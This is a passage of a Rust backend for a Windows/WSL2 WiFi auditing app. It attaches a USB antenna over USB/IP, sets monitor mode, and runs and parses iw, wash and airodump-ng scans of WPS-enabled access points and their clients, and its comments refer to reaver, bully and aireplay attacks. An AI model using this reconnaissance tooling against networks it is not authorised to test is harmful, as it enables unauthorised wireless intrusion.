//! Motor Linux headless (WSL2, distro `uifipill-wps`) para WiFi USB real:
//! escaneo de redes (`iw`), WPS (`wash`) y clientes (`airodump-ng`).
//!
//! La antena USB se pasa desde Windows con USB/IP (`usbipd` ya tiene el
//! dispositivo compartido; el attach lo hace el cliente `usbip` dentro de
//! WSL porque `usbipd attach` intenta cargar `vhci_hcd` como módulo y en
//! nuestro kernel va integrado). Config en `config/uifipill.json` (`linux`).

use serde::Serialize;
use std::io::{BufRead, BufReader};
use std::sync::{Arc, Mutex, OnceLock};
use std::process::{Stdio};
use std::thread;
use tauri::command;
use tauri::Emitter;

#[derive(Serialize)]
pub struct LinuxStatus {
    pub ready: bool,
    pub distro: String,
    pub kernel: String,
    pub interfaces: Vec<String>,
    pub message: String,
}

#[derive(Serialize, Clone, Default)]
pub struct LinuxNetwork {
    pub bssid: String,
    pub ssid: String,
    pub channel: u8,
    pub freq: u16,
    pub signal: i32,
    pub security: String,
    // WPS IE del beacon/probe (parseado de `iw scan`): el escaneo lo mide para
    // TODAS las redes, así la columna WPS no depende de una segunda pasada wash.
    #[serde(default)]
    pub wps_known: bool,
    #[serde(default)]
    pub wps_version: String,
    #[serde(default)]
    pub wps_locked: bool,
    #[serde(default)]
    pub wps_seen: bool,
    // Detalle del IE WPS (0x1008/0x1012/0x1041/0x1044): la UI lo usa para
    // "PIN etiqueta/teclado", "solo PBC", estado y registrar seleccionado.
    #[serde(default)]
    pub wps_config_methods: Option<u16>,
    #[serde(default)]
    pub wps_password_id: Option<u16>,
    #[serde(default)]
    pub wps_state: Option<u8>,
    #[serde(default)]
    pub wps_selected_registrar: bool,
    // Clients visibles en el BSS Load (station count) del beacon: cota inferior
    // sin MACs. `None` = el AP no publica BSS Load (→ «–»); `Some(0)` = BSS
    // Load real con 0 clientes (se muestra como 0 (BSS Load), distinto de «-»).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub station_count: Option<i32>,
}

#[derive(Serialize, Clone)]
pub struct LinuxWpsEntry {
    pub bssid: String,
    pub essid: String,
    pub channel: u8,
    pub wps_version: String,
    pub wps_locked: bool,
    pub vendor: String,
    #[serde(default)]
    pub signal: i32,
    #[serde(default)]
    pub wps_config_methods: Option<u16>,
    #[serde(default)]
    pub wps_password_id: Option<u16>,
    #[serde(default)]
    pub wps_state: Option<u8>,
    #[serde(default)]
    pub wps_selected_registrar: bool,
}

#[derive(Serialize, Clone)]
pub struct LinuxClient {
    pub mac: String,
    pub bssid: String,
    pub frames: u32,
    pub signal: i32,
}

/// AP visto en las filas de BSS del CSV de airodump (no necesita cliente).
#[derive(Serialize, Clone, Default)]
pub struct LinuxAp {
    pub bssid: String,
    pub essid: String,
    pub channel: u8,
    pub freq: u16,
    pub signal: i32,
}

#[derive(Serialize, Default)]
pub struct LinuxResult {
    pub success: bool,
    pub message: String,
    pub networks: Vec<LinuxNetwork>,
    pub wps: Vec<LinuxWpsEntry>,
    pub clients: Vec<LinuxClient>,
    pub aps: Vec<LinuxAp>,
    pub output: String,
}

impl LinuxResult {
    fn fail(msg: String) -> Self {
        LinuxResult { success: false, message: msg, ..Default::default() }
    }
}

fn distro() -> String {
    crate::app_config::text("linux.distro", "uifipill-wps")
}

fn valid_busid(s: &str) -> bool {
    s.split('-').count() >= 2 && s.chars().all(|c| c.is_ascii_digit() || c == '-' || c == '.')
}

static LINUX_ANTENNA: Mutex<Option<String>> = Mutex::new(None);

/// Serializa TODAS las operaciones RF sobre la antena USB en WSL: iw, wash,
/// airodump, reaver, bully, aireplay, captura y estado. Antes wash/airodump
/// podían solaparse con reaver y pisarse el canal/modo monitor (o quedarse sin
/// interfaz) porque cada uno adjuntaba y cambiaba de modo por su lado.
static RF_LOCK: Mutex<()> = Mutex::new(());

fn rf_guard() -> std::sync::MutexGuard<'static, ()> {
    RF_LOCK.lock().unwrap_or_else(|e| e.into_inner())
}

/// Antena Linux activa (selector UI o `linux.antennaId` de la config). Las
/// operaciones que fuerzan otra antena (p.ej. reaver 2,4 → RT73) la pasan
/// explícita y NO mutan este global: antes el swap temporal intoxicaba a
/// cualquier wash/airodump concurrente.
fn active_antenna_id() -> String {
    let selected = LINUX_ANTENNA.lock().ok().and_then(|g| g.clone());
    selected.unwrap_or_else(|| crate::app_config::text("linux.antennaId", "a69c:8d83"))
}

/// La otra antena soportada (AIC <-> RT73) para respaldo real si la activa
/// no aparece en Linux (p. ej. AIC con probe -110; RT73 sigue operativa 2,4).
fn other_antenna_id(id: &str) -> &'static str {
    if id.eq_ignore_ascii_case("148f:2573") { "a69c:8d83" } else { "148f:2573" }
}

/// Recuerda la antena que realmente ha respondido en WSL (solo tras exito
/// real: interfaz visible / redes escaneadas). Evita que el siguiente comando
/// vuelva a intentar una antena muerta.
fn remember_antenna(id: &str) {
    if let Ok(mut guard) = LINUX_ANTENNA.lock() {
        *guard = Some(id.trim().to_lowercase());
    }
}

/// Backoff por antena cuando el attach/probe falla (p. ej. AIC con errno -110
/// o interfaz que no aparece). Sin esto cada escaneo reintentaba el AIC 30 s
/// y el auto-rescan dejaba la UI eternamente "Escaneando". Pasado el plazo se
/// reintenta solo (por si se repluguea la antena).
const ANTENNA_BACKOFF_SECS: u64 = 90;
static ANTENNA_BACKOFF: Mutex<Vec<(String, std::time::Instant)>> = Mutex::new(Vec::new());

fn mark_antenna_down(id: &str) {
    let key = id.trim().to_lowercase();
    let now = std::time::Instant::now();
    if let Ok(mut guard) = ANTENNA_BACKOFF.lock() {
        guard.retain(|(k, _)| k != &key);
        guard.push((key, now));
    }
}

fn clear_antenna_down(id: &str) {
    let key = id.trim().to_lowercase();
    if let Ok(mut guard) = ANTENNA_BACKOFF.lock() {
        guard.retain(|(k, _)| k != &key);
    }
}

/// Segundos restantes de backoff de una antena (0 = disponible para probar).
fn antenna_backoff_remaining(id: &str) -> u64 {
    let key = id.trim().to_lowercase();
    let now = std::time::Instant::now();
    if let Ok(guard) = ANTENNA_BACKOFF.lock() {
        if let Some((_, ts)) = guard.iter().find(|(k, _)| k == &key) {
            let elapsed = now.saturating_duration_since(*ts).as_secs();
            return ANTENNA_BACKOFF_SECS.saturating_sub(elapsed);
        }
    }
    0
}

/// BUSID de la antena WiFi USB en `usbipd list` (por defecto AIC 5/2.4 a69c:8d83; RT73 148f:2573 como alternativa 2.4).
fn antenna_busid_for(id: &str) -> Result<String, String> {
    let out = crate::process_util::hidden_command("usbipd")
        .arg("list")
        .output()
        .map_err(|e| format!("usbipd no disponible: {e}"))?;
    let text = String::from_utf8_lossy(&out.stdout);
    text.lines()
        .find(|l| l.contains(id))
        .and_then(|l| l.split_whitespace().next())
        .filter(|b| valid_busid(b))
        .map(|b| b.to_string())
        .ok_or_else(|| format!("antena {id} no presente en usbipd list"))
}


/// Selecciona la antena Linux para las siguientes operaciones (RT73 o AIC).
#[command]
pub fn linux_set_antenna(id: String) -> Result<String, String> {
    let id = id.trim().to_lowercase();
    if id != "148f:2573" && id != "a69c:8d83" {
        return Err(format!("antena no reconocida: {id}"));
    }
    if let Ok(mut guard) = LINUX_ANTENNA.lock() {
        *guard = Some(id.clone());
    }
    // Elegir la antena a mano fuerza un reintento inmediato (p. ej. tras
    // replugarla), sin esperar al backoff.
    clear_antenna_down(&id);
    Ok(id)
}

/// Segundos de ataque del motor Linux desde `config/uifipill.json`
/// (nada de 45/90/300 hardcodeados en cada comando). 20 s mínimo, 3600 s máximo.
fn linux_cfg_seconds(path: &str, default: u64) -> u64 {
    crate::app_config::num(path, default).clamp(20, 3600)
}

static SCRIPT_SEQ: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

static APP_HANDLE: OnceLock<tauri::AppHandle> = OnceLock::new();

pub fn set_app_handle(h: tauri::AppHandle) {
    let _ = APP_HANDLE.set(h);
}

fn app_handle() -> Option<tauri::AppHandle> {
    APP_HANDLE.get().cloned()
}

fn emit_linux_line(app: Option<&tauri::AppHandle>, stream: &str, line: &str) {
    if let Some(a) = app {
        let _ = a.emit(
            "linux-output",
            serde_json::json!({ "stream": stream, "line": line }),
        );
    }
}

fn run_script(script: &str) -> Result<String, String> {
    run_script_opts(script, true)
}

/// Igual que `run_script` pero sin emitir cada línea a la consola de la UI.
/// Se usa para salidas masivas (iw scan, CSV de airodump, estado): emitirlas
/// inundaba la consola y ralentizaba la UI sin aportar nada.
fn run_script_quiet(script: &str) -> Result<String, String> {
    run_script_opts(script, false)
}

fn run_script_opts(script: &str, stream_output: bool) -> Result<String, String> {
    // `wsl.exe ... sh -c` no siempre hereda el PATH de login y, con scripts
    // largos/citados, WSL puede manglearlos. Se escribe el script en un archivo
    // temporal y se ejecuta con `sh <ruta>`: preserva comillas y PATH.
    //
    // Streaming (2026-12-24): cada línea de stdout/stderr se emite por el evento
    // Tauri `linux-output` para que la consola muestre el feedback directo de
    // Linux mientras reaver/bully/aireplay corren. La salida completa sigue
    // llegando en `LinuxResult.output` para parsers y para el panel del motor.
    let full = format!(
        "export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; {script}"
    );
    let seq = SCRIPT_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let tmp = std::env::temp_dir().join(format!(
        "uifipill_linux_{}_{}.sh",
        std::process::id(),
        seq
    ));
    std::fs::write(&tmp, &full)
        .map_err(|e| format!("no se pudo escribir el script temporal: {e}"))?;
    let wsl_path = win_path_to_wsl(&tmp.to_string_lossy());
    let app = app_handle();
    let mut child = crate::process_util::hidden_command("wsl.exe")
        .args(["-d", &distro(), "--exec", "sh", &wsl_path])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("no se pudo lanzar WSL: {e}"))?;
    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| "WSL no devolvió stdout".to_string())?;
    let stderr = child
        .stderr
        .take()
        .ok_or_else(|| "WSL no devolvió stderr".to_string())?;

    let out_buf = Arc::new(Mutex::new(String::new()));
    let err_buf = Arc::new(Mutex::new(String::new()));

    let out_app = app.clone();
    let out_data = out_buf.clone();
    let h1 = thread::spawn(move || {
        let reader = BufReader::new(stdout);
        let mut text = String::new();
        for line in reader.lines() {
            let Ok(line) = line else { break };
            text.push_str(&line);
            text.push('\n');
            if stream_output {
                emit_linux_line(out_app.as_ref(), "stdout", &line);
            }
        }
        *out_data
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = text;
    });

    let err_app = app.clone();
    let err_data = err_buf.clone();
    let h2 = thread::spawn(move || {
        let reader = BufReader::new(stderr);
        let mut text = String::new();
        for line in reader.lines() {
            let Ok(line) = line else { break };
            text.push_str("[stderr] ");
            text.push_str(&line);
            text.push('\n');
            if stream_output {
                emit_linux_line(err_app.as_ref(), "stderr", &line);
            }
        }
        *err_data
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = text;
    });

    let _ = child.wait();
    let _ = h1.join();
    let _ = h2.join();
    let _ = std::fs::remove_file(&tmp);

    let mut text = out_buf
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .clone();
    let err = err_buf
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .clone();
    if !err.trim().is_empty() {
        if !text.ends_with('\n') {
            text.push('\n');
        }
        text.push_str(&err);
    }
    Ok(text)
}

/// No se libera la antena al terminar: el `usbip detach` de esta build solo
/// acepta puerto (`-p`) y no busid, y `-p 0` es ambiguo con dos antenas
/// (podía soltar el AIC). Se dejan adjuntas en WSL para reutilizar; para
/// Windows se libera desde la acción/CLI de USB/IP, no aquí.
fn detach_script(_busid: &str) -> String {
    String::new()
}

/// Prefijo: adjunta la antena a WSL (idempotente) y resuelve `$iface`.
/// AIC (a69c:8d83): si la interfaz aic8800 ya existe, la reutiliza; si no, carga los
/// módulos **antes** de attach y reintenta. No hace el ciclo destructivo
/// detach-all/attach que dejaba el AIC sin probe (errno -110). RT73 reutiliza
/// su interfaz por driver. Ninguna se libera al terminar: el `usbip detach` de
/// esta build solo acepta puerto (`-p`) y `-p 0` es ambiguo con dos antenas
/// (podía soltar el AIC). Se quedan adjuntas en WSL para reutilizar; para
/// Windows se liberan por CLI/acción, no aquí.
fn attach_and_iface(id: &str, busid: &str) -> String {
    let detach = detach_script(busid);
    // El tipo de antena va por id (VID:PID), no por busid: un replug cambia
    // el bus (medido 3-2 -> 3-4) y el script antiguo dejaba de cargar el FW AIC.
    let aic = if id.eq_ignore_ascii_case("a69c:8d83") { "1" } else { "0" };
    format!(
        "trap '{detach}' EXIT; \
         iface=''; \
         for i in 1 2 3; do \
           if [ '{aic}' = '1' ]; then \
             for c in $(iw dev 2>/dev/null | awk '/Interface/ {{print $2}}'); do \
u=$(cat \"/sys/class/net/$c/device/uevent\" 2>/dev/null); \
              d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
              case \"$u $d\" in *a69c*|*aic8800*) iface=\"$c\"; break 2;; esac; \
             done; \
           else \
             for c in $(iw dev 2>/dev/null | awk '/Interface/ {{print $2}}'); do \
               d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
               case \"$d\" in *rt73*) iface=\"$c\"; break 2;; esac; \
             done; \
           fi; \
           [ -n \"$iface\" ] && break; \
           sleep 1; \
         done; \
         if [ -z \"$iface\" ]; then \
           if [ '{aic}' = '1' ]; then \
              [ -e /lib/firmware/fmacfw.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fmacfw_8800d80_u02.bin /lib/firmware/fmacfw.bin; \
              [ -e /lib/firmware/fw_patch.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_8800d80_u02.bin /lib/firmware/fw_patch.bin; \
              [ -e /lib/firmware/fw_adid.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_adid_8800d80_u02.bin /lib/firmware/fw_adid.bin; \
              [ -e /lib/firmware/fw_patch_table.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_table_8800d80_u02.bin /lib/firmware/fw_patch_table.bin; \
              [ -e /lib/firmware/aic_userconfig.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig.txt /lib/firmware/aic_userconfig.txt; \
              [ -e /lib/firmware/aic_userconfig_8800d80.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig_8800d80.txt /lib/firmware/aic_userconfig_8800d80.txt; \
           fi; \
           hostip=$(ip route | awk '/^default/ {{print $3; exit}}'); \
           echo \"HOST=$hostip\"; \
           attached=0; \
           for a in 1 2 3; do \
             if usbip attach -r \"$hostip\" -b {busid} 2>/dev/null; then attached=1; break; fi; \
             sleep 1; \
           done; \
           [ \"$attached\" = 1 ] || true; \
            sleep 2; \
           if [ '{aic}' = '1' ]; then \
              [ -e /lib/firmware/fmacfw.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fmacfw_8800d80_u02.bin /lib/firmware/fmacfw.bin; \
              [ -e /lib/firmware/fw_patch.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_8800d80_u02.bin /lib/firmware/fw_patch.bin; \
              [ -e /lib/firmware/fw_adid.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_adid_8800d80_u02.bin /lib/firmware/fw_adid.bin; \
              [ -e /lib/firmware/fw_patch_table.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_table_8800d80_u02.bin /lib/firmware/fw_patch_table.bin; \
              [ -e /lib/firmware/aic_userconfig.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig.txt /lib/firmware/aic_userconfig.txt; \
              [ -e /lib/firmware/aic_userconfig_8800d80.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig_8800d80.txt /lib/firmware/aic_userconfig_8800d80.txt; \
              modprobe aic_load_fw 2>/dev/null || true; \
              modprobe aic8800_fdrv 2>/dev/null || true; \
              sleep 2; \
           fi; \
           for i in 1 2 3 4 5 6; do \
             if [ '{aic}' = '1' ]; then \
               for c in $(iw dev 2>/dev/null | awk '/Interface/ {{print $2}}'); do \
                 d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
                 u=$(cat \"/sys/class/net/$c/device/uevent\" 2>/dev/null); \
                  d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
                  case \"$u $d\" in *a69c*|*aic8800*) iface=\"$c\"; break 2;; esac; \
               done; \
             else \
               iface=$(iw dev 2>/dev/null | awk '/Interface/ {{print $2; exit}}'); \
             fi; \
             [ -n \"$iface\" ] && break; \
             sleep 1; \
           done; \
         fi; \
         if [ -z \"$iface\" ]; then echo SIN_ANTENA; if [ '{aic}' = '1' ]; then dmesg | grep -iE \"MM_SET_STACK|-110|aicwf_usb_probe|probe of\" | tail -6; fi; exit 2; fi; \\
         echo \"LINUX_IFACE=$iface DRIVER=$(basename \"$(readlink -f \"/sys/class/net/$iface/device/driver\" 2>/dev/null)\")\"; \
         if [ '{aic}' = '1' ]; then \
           for i in 1 2 3; do ip link set \"$iface\" up 2>/dev/null && break; sleep 1; done; \
         fi; "
    )
}


const SET_MONITOR: &str = "ip link set \"$iface\" down 2>/dev/null; for i in 1 2 3; do iw dev \"$iface\" set type monitor && break; sleep 1; done; ip link set \"$iface\" up; ";
const SET_MONITOR_MAC: &str = "ip link set \"$iface\" down 2>/dev/null; ip link set \"$iface\" address \"$(cat /sys/class/net/$iface/address 2>/dev/null)\" 2>/dev/null; iw dev \"$iface\" set type monitor 2>/dev/null; ip link set \"$iface\" up 2>/dev/null; ";
const SET_MANAGED: &str = "ip link set \"$iface\" down 2>/dev/null; iw dev \"$iface\" set type managed 2>/dev/null; ip link set \"$iface\" up; ";

#[tauri::command]
pub fn export_console_log(lines: Vec<String>) -> Result<String, String> {
    let dir = std::env::var("USERPROFILE")
        .map(|p| format!("{p}\\Documents\\UIFIPILL_logs"))
        .unwrap_or_else(|_| std::env::temp_dir().to_string_lossy().to_string());
    std::fs::create_dir_all(&dir)
        .map_err(|e| format!("no se pudo crear {dir}: {e}"))?;
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let path = format!("{dir}\\uifipill_logs_{ts}.txt");
    let mut content = String::from("UIFIPILL - export de consola\n");
    content.push_str(&format!("Lineas: {}\n\n", lines.len()));
    content.push_str(&lines.join("\n"));
    if !lines.is_empty() && !lines.last().map(|l| l.ends_with('\n')).unwrap_or(false) {
        content.push('\n');
    }
    std::fs::write(&path, content).map_err(|e| format!("no se pudo escribir {path}: {e}"))?;
    Ok(path)
}

fn first_lines(text: &str, n: usize) -> String {
    text.lines().take(n).collect::<Vec<_>>().join(" | ")
}

fn sin_antena_message(out: &str) -> String {
    let aic_hint = if out.contains("-110") || out.contains("MM_SET_STACK") {
        " Detectado fallo de probe AIC (-110): prueba el botón 'Recuperar AIC (soft, admin)' (experimental, UAC); si no basta, power-cycle/replug (única recuperación confirmada)."
    } else {
        " Si es AIC, desconecta/reconecta la antena (power-cycle) y reintenta: el detach/attach por software no siempre la recupera."
    };
    format!(
        "Antena no visible en Linux (USB/IP sin adjuntar).{} Salida: {}",
        aic_hint,
        first_lines(out, 30)
    )
}

fn freq_to_channel(freq: u16) -> u8 {
    match freq {
        2412..=2472 => (((freq as u32) - 2407) / 5) as u8,
        2484 => 14,
        5000..=5895 => (((freq as u32) - 5000) / 5) as u8,
        _ => 0,
    }
}

fn parse_iw_scan(text: &str) -> Vec<LinuxNetwork> {
    #[derive(Default)]
    struct Cur {
        net: LinuxNetwork,
        rsn: bool,
        wpa: bool,
        privacy: bool,
        wps_active: bool,
    }
    fn parse_methods(s: &str) -> u16 {
        let mut bits = 0u16;
        for part in s.split(',') {
            match part.trim() {
                "USB" => bits |= 1 << 0,
                "Ethernet" => bits |= 1 << 1,
                "Label" => bits |= 1 << 2,
                "Display" => bits |= 1 << 3,
                "Ext. NFC" => bits |= 1 << 4,
                "Int. NFC" => bits |= 1 << 5,
                "NFC Intf." => bits |= 1 << 6,
                "PBC" => bits |= 1 << 7,
                "Keypad" => bits |= 1 << 8,
                _ => {}
            }
        }
        bits
    }
    fn parse_hex_u8(s: &str) -> Option<u8> {
        let t = s.trim();
        let tok = t.split_whitespace().next()?.trim_start_matches("0x").trim_start_matches("0X");
        u8::from_str_radix(tok, 16).ok()
    }
    fn flush(cur: &mut Option<Cur>, out: &mut Vec<LinuxNetwork>) {
        if let Some(c) = cur.take() {
            let mut net = c.net;
            net.security = if c.rsn {
                "WPA2".into()
            } else if c.wpa {
                "WPA".into()
            } else if c.privacy {
                "WEP".into()
            } else {
                "Abierta".into()
            };
            // iw sólo imprime el bloque WPS si el IE está presente: ausencia = no
            // anuncia WPS (medido), no «sin medir».
            net.wps_seen = !net.wps_known;
            out.push(net);
        }
    }
    let mut out = Vec::new();
    let mut cur: Option<Cur> = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(rest) = t.strip_prefix("BSS ") {
            // Solo un encabezado real `BSS xx:xx:xx:xx:xx:xx(on iface)` abre red.
            // `BSS Load:` (IE del beacon) tambi�n empieza por "BSS " tras trim y
            // antes hac�a flush: se perd�an WPS/WPA/RSN que vienen despu�s.
            let mac = rest.split('(').next().unwrap_or("").trim().to_lowercase();
            if mac.len() == 17 && mac.contains(':') {
                flush(&mut cur, &mut out);
                cur = Some(Cur { net: LinuxNetwork { bssid: mac, ..Default::default() }, ..Default::default() });
                continue;
            }
        }
        let Some(c) = cur.as_mut() else { continue };
        // BSS Load: "* station count: N" (cota inferior de clientes del beacon).
        if let Some(v) = t.strip_prefix("* station count:") {
            c.net.station_count = v.trim().parse::<i32>().ok();
            continue;
        }
        // Bloque WPS de iw: el encabezado ("WPS:") sólo aparece si el IE está
        // presente; sus líneas " * ..." traen versión, métodos, PIN/PBC, estado,
        // registrar seleccionado y bloqueo.
        if t.starts_with("WPS:") {
            c.wps_active = true;
            c.net.wps_known = true;
            if let Some(v) = t.split("Version:").nth(1) {
                c.net.wps_version = v.split_whitespace().next().unwrap_or("").to_string();
            }
            continue;
        }
        if c.wps_active {
            if t.is_empty() {
                continue;
            }
            if t.starts_with('*') {
                if let Some(v) = t.strip_prefix("* Version:") {
                    c.net.wps_version = v.split_whitespace().next().unwrap_or("").to_string();
                } else if let Some(v) = t.strip_prefix("* Wi-Fi Protected Setup State:") {
                    c.net.wps_state = v.split_whitespace().next().and_then(|x| x.parse::<u8>().ok());
                } else if let Some(v) = t.strip_prefix("* AP setup locked:") {
                    c.net.wps_locked = parse_hex_u8(v).map(|x| x != 0).unwrap_or(false);
                } else if let Some(v) = t.strip_prefix("* Device Password ID:") {
                    c.net.wps_password_id = v.split_whitespace().next().and_then(|x| x.parse::<u16>().ok());
                } else if let Some(v) = t.strip_prefix("* Selected Registrar Config methods:") {
                    // Métodos anunciados por el registrar seleccionado; no son
                    // los del AP (0x1008) y la UI usa wps_config_methods.
                    let _ = v;
                } else if let Some(v) = t.strip_prefix("* Config methods:") {
                    c.net.wps_config_methods = Some(parse_methods(v));
                } else if let Some(v) = t.strip_prefix("* Selected Registrar:") {
                    c.net.wps_selected_registrar = parse_hex_u8(v).map(|x| x != 0).unwrap_or(false);
                }
                continue;
            }
            c.wps_active = false;
        }
        if let Some(v) = t.strip_prefix("freq:") {
            // iw puede imprimir "freq: 2412.0" (float): el canal actual lo
            // perdía y las redes quedaban CH0.
            c.net.freq = v.trim().parse::<f32>().unwrap_or(0.0) as u16;
            c.net.channel = freq_to_channel(c.net.freq);
        } else if let Some(v) = t.strip_prefix("signal:") {
            c.net.signal = v
                .split_whitespace()
                .next()
                .and_then(|x| x.parse::<f32>().ok())
                .map(|x| x as i32)
                .unwrap_or(0);
        } else if let Some(v) = t.strip_prefix("SSID:") {
            c.net.ssid = v.trim().to_string();
        } else if t.starts_with("capability:") {
            c.privacy = t.contains("Privacy");
        } else if t.starts_with("RSN:") {
            c.rsn = true;
        } else if t.starts_with("WPA:") {
            c.wpa = true;
        }
    }
    flush(&mut cur, &mut out);
    out
}

fn parse_wash_hex(v: &serde_json::Value) -> Option<u16> {
    match v {
        serde_json::Value::String(s) => {
            let t = s.trim();
            let t = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")).unwrap_or(t);
            u16::from_str_radix(t, 16).ok()
        }
        serde_json::Value::Number(n) => n.as_u64().map(|x| x as u16),
        _ => None,
    }
}

/// Fila JSON de `wash -j` (un objeto por línea, ver `wps_data_to_json`).
fn parse_wash_json_line(line: &str) -> Option<LinuxWpsEntry> {
    let start = line.find('{')?;
    let end = line.rfind('}')?;
    if end <= start {
        return None;
    }
    let v: serde_json::Value = serde_json::from_str(&line[start..=end]).ok()?;
    let bssid = v.get("bssid")?.as_str()?.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return None;
    }
    let field = |k: &str| {
        v.get(k)
            .and_then(|x| x.as_str())
            .unwrap_or("")
            .trim()
            .to_string()
    };
    let essid = {
        let e = field("essid");
        if e.is_empty() { field("wps_ssid") } else { e }
    };
    let vendor = {
        let m = field("wps_manufacturer");
        if m.is_empty() { field("vendor_oui") } else { m }
    };
    let channel = v.get("channel").and_then(|x| x.as_u64()).unwrap_or(0) as u8;
    let wps_version = match v.get("wps_version").and_then(|x| x.as_u64()) {
        Some(x) if x > 0 => format!("{}.{}", x >> 4, x & 0xf),
        _ => String::new(),
    };
    let wps_locked = v.get("wps_locked").and_then(|x| x.as_u64()).map(|x| x == 1).unwrap_or(false);
    let wps_state = v.get("wps_state").and_then(|x| x.as_u64()).map(|x| x as u8);
    let wps_password_id = v.get("wps_device_password_id").and_then(parse_wash_hex);
    let wps_config_methods = v.get("wps_config_methods").and_then(parse_wash_hex);
    let wps_selected_registrar = v
        .get("wps_selected_registrar")
        .and_then(parse_wash_hex)
        .map(|x| x != 0)
        .unwrap_or(false);
    let signal = v.get("rssi").and_then(|x| x.as_i64()).unwrap_or(0) as i32;
    Some(LinuxWpsEntry {
        bssid,
        essid,
        channel,
        wps_version,
        wps_locked,
        vendor,
        signal,
        wps_config_methods,
        wps_password_id,
        wps_state,
        wps_selected_registrar,
    })
}

/// Fila de texto de wash. Formato fijo `%17s  %3d  %.2d  %s  %3s  %8s  %s`:
/// BSSID [0..17], canal [19..22], WPS [29..32], Lck [34..37], vendor [39..47]
/// (8 espacios si vacío), ESSID desde [49..]. El split por espacios rompía las
/// filas con vendor en blanco; se corta por columnas y si la fila no encaja se
/// cae a un split tolerante (filas desalineadas o con Progr de `-p`).
fn parse_wash_text_line(line: &str) -> Option<LinuxWpsEntry> {
    let line = line.trim_end_matches(['\r', '\n']);
    let bssid_fixed = line.get(0..17).map(|s| s.trim().to_lowercase()).unwrap_or_default();
    let lck_fixed = line.get(34..37).map(|s| s.trim()).unwrap_or("");
    if valid_mac(&bssid_fixed)
        && (lck_fixed.eq_ignore_ascii_case("yes") || lck_fixed.eq_ignore_ascii_case("no"))
    {
        let channel = line.get(19..22).and_then(|s| s.trim().parse::<u8>().ok()).unwrap_or(0);
        let wps_version = line.get(29..32).map(|s| s.trim().to_string()).unwrap_or_default();
        let tail = line.get(39..).unwrap_or("");
        let blank_vendor = tail.len() >= 10 && tail.as_bytes()[..10].iter().all(|b| *b == b' ');
        let (vendor, essid) = if blank_vendor {
            (String::new(), tail.trim().to_string())
        } else {
            (
                tail.get(0..8).unwrap_or("").trim().to_string(),
                tail.get(8..).unwrap_or("").trim().to_string(),
            )
        };
        let signal = line.get(23..28).and_then(|s| s.trim().parse::<i32>().ok()).unwrap_or(0);
        return Some(LinuxWpsEntry {
            bssid: bssid_fixed,
            essid,
            channel,
            wps_version,
            wps_locked: lck_fixed.eq_ignore_ascii_case("yes"),
            vendor,
            signal,
            wps_config_methods: None,
            wps_password_id: None,
            wps_state: None,
            wps_selected_registrar: false,
        });
    }
    let p: Vec<&str> = line.split_whitespace().collect();
    if p.len() < 5 || p[0].len() != 17 || !p[0].contains(':') {
        return None;
    }
    let (vendor, essid) = if p.len() >= 7 {
        (p[5].to_string(), p[6..].join(" "))
    } else {
        (String::new(), p[5..].join(" "))
    };
    Some(LinuxWpsEntry {
        bssid: p[0].to_lowercase(),
        essid,
        channel: p[1].parse().unwrap_or(0),
        wps_version: p[3].to_string(),
        wps_locked: p[4].eq_ignore_ascii_case("yes"),
        vendor,
        signal: p[2].parse().unwrap_or(0),
        wps_config_methods: None,
        wps_password_id: None,
        wps_state: None,
        wps_selected_registrar: false,
    })
}

fn parse_wash(text: &str) -> Vec<LinuxWpsEntry> {
    let mut out = Vec::new();
    for line in text.lines() {
        let t = line.trim();
        if t.is_empty()
            || t.starts_with("BSSID")
            || t.starts_with("---")
            || t.starts_with('[')
            || t.starts_with("Wash v")
        {
            continue;
        }
        if t.contains('{') {
            if let Some(e) = parse_wash_json_line(t) {
                out.push(e);
                continue;
            }
        }
        if let Some(e) = parse_wash_text_line(line) {
            out.push(e);
        }
    }
    out
}

fn parse_airodump_csv(text: &str) -> Vec<LinuxClient> {
    let mut out = Vec::new();
    let mut in_sta = false;
    for line in text.lines() {
        let t = line.trim();
        if t.starts_with("Station MAC") {
            in_sta = true;
            continue;
        }
        if !in_sta {
            continue;
        }
        let p: Vec<&str> = t.split(',').map(|s| s.trim()).collect();
        if p.len() < 6 || p[0].len() != 17 {
            continue;
        }
        out.push(LinuxClient {
            mac: p[0].to_lowercase(),
            bssid: p[5].to_lowercase(),
            frames: p[4].parse().unwrap_or(0),
            signal: p[3].parse().unwrap_or(0),
        });
    }
    out
}

/// APs de las filas BSS del CSV (antes de la secuencia "Station MAC"). El
/// cliente necesita esto para pintar APs que el escaneo iw no vio pero sí
/// airodump (44:3B..., B4:B0..., CC:ED... en los logs).
fn parse_airodump_aps(text: &str) -> Vec<LinuxAp> {
    let mut out = Vec::new();
    let mut in_sta = false;
